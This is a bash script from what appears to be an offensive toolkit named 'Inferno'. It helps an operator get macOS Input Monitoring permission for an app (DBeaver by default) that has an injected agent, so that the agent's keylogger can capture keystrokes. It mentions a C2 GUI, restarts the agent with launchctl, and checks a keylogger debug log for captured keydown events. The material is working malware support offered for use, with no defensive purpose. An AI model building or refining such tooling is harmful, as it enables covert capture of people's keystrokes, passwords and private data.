#!/usr/bin/env bash
# ═══════════════════════════════════════════════════════════════════════
# Inferno — Grant macOS Input Monitoring (TCC) to the injected target
# ═══════════════════════════════════════════════════════════════════════
#
# PROBLEM
#   The injected agent cannot create a CGEventTap even though the target
#   app (e.g. DBeaver) appears in System Settings → Privacy & Security →
#   Accessibility. Root cause (confirmed on macOS 15.6): CGEventTapCreate
#   for keyboard events requires the INPUT MONITORING TCC permission
#   (kTCCServiceListenEvent), which is a SEPARATE category from
#   Accessibility. Diagnostically: AXIsProcessTrusted()=1 but
#   CGPreflightListenEventAccess()=0 → the tap is denied.
#
# FIX
#   Grant the target app "Input Monitoring" in System Settings →
#   Privacy & Security → Input Monitoring. Accessibility alone is not
#   sufficient for event taps on modern macOS.
#
# USAGE
#   ./scripts/regrant_tcc_accessibility.sh [path-to-app]
#
#   Default target: /Applications/DBeaver.app
# ═══════════════════════════════════════════════════════════════════════

set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
APP_PATH="${1:-/Applications/DBeaver.app}"

if [[ ! -d "$APP_PATH" ]]; then
    echo "[regrant] Error: $APP_PATH not found." >&2
    exit 1
fi

EXEC_PATH="$APP_PATH/Contents/MacOS"
BIN_NAME="$(/usr/libexec/PlistBuddy -c "Print :CFBundleExecutable" "$APP_PATH/Contents/Info.plist" 2>/dev/null || true)"
if [[ -z "$BIN_NAME" ]]; then
    # Fallback: executable name = bundle name minus .app
    BIN_NAME="$(basename "$APP_PATH" .app)"
fi
EXEC="$EXEC_PATH/$BIN_NAME"
BUNDLE_ID="$(/usr/libexec/PlistBuddy -c "Print :CFBundleIdentifier" "$APP_PATH/Contents/Info.plist" 2>/dev/null || echo unknown)"

echo "═══════════════════════════════════════════════════════════════════"
echo "  Inferno — Grant macOS Input Monitoring (TCC)"
echo "═══════════════════════════════════════════════════════════════════"
echo "  Target app : $APP_PATH"
echo "  Bundle ID  : $BUNDLE_ID"
echo "  Executable : $EXEC"
echo ""

echo "▶ Current code signature of the target:"
if codesign -dv --verbose=4 "$EXEC" 2>/dev/null; then
    SIG_LINE="$(codesign -dv "$EXEC" 2>&1 | grep -E 'Signature=|TeamIdentifier=' | tr '\n' ' ')"
    echo "  $SIG_LINE"
else
    echo "  (could not read signature — is the binary present and executable?)"
fi
echo ""

# ── Determine the running state ─────────────────────────────────────────
# Process name may differ in case from the on-disk executable name (macOS
# shows the bundle executable as "DBeaver" while the file is "dbeaver"),
# so match the basename case-insensitively against running processes.
RUNNING_PID="$(ps -axo pid=,comm= | awk -v b="$BIN_NAME" 'index(tolower($2), tolower(b)) {print $1; exit}' || true)"
echo "▶ Running instances:"
if [[ -n "$RUNNING_PID" ]]; then
    echo "  pid $RUNNING_PID is running ($BIN_NAME)"
else
    echo "  none — the target is not currently running."
fi
echo ""

echo "▶ Next steps — macOS 13+ (SIP protects the TCC database, so this"
echo "   must be done from System Settings, not the shell):"
echo ""
echo "  1. Open System Settings:"
echo "       open \"x-apple.systempreferences:com.apple.preference.security?Privacy_ListenEvent\""
echo ""
echo "  2. In the INPUT MONITORING list, find \"$BIN_NAME\"."
echo "     - If it is NOT listed: add it via the '+' button and enable it."
echo "       Path: $APP_PATH/Contents/MacOS/$BIN_NAME"
echo "     - If it is listed but unchecked: CHECK it."
echo "     - If macOS shows a prompt \"$BIN_NAME would like to monitor input\""
echo "       click Allow / OK."
echo ""
echo "  3. ALSO verify Accessibility is granted (needed alongside):"
echo "       open \"x-apple.systempreferences:com.apple.preference.security?Privacy_Accessibility\""
echo "     Ensure $BIN_NAME is checked there too."
echo ""
echo "  4. Restart the target so the agent starts fresh with the grants:"
echo "       launchctl kickstart -k gui/\$(id -u)/com.inferno.agent"
echo ""
echo "  5. Verify the keylogger now captures events — toggle the eye button"
echo "     OFF/ON in the C2 GUI, then check:"
echo "       cat /tmp/keylogger_debug.log"
echo "     You should see Listen=1 and a non-zero tap pointer (e.g."
echo "     0x600003608800), then '[cb] keydown keycode=...' lines as you type."
echo ""
echo "═══════════════════════════════════════════════════════════════════"
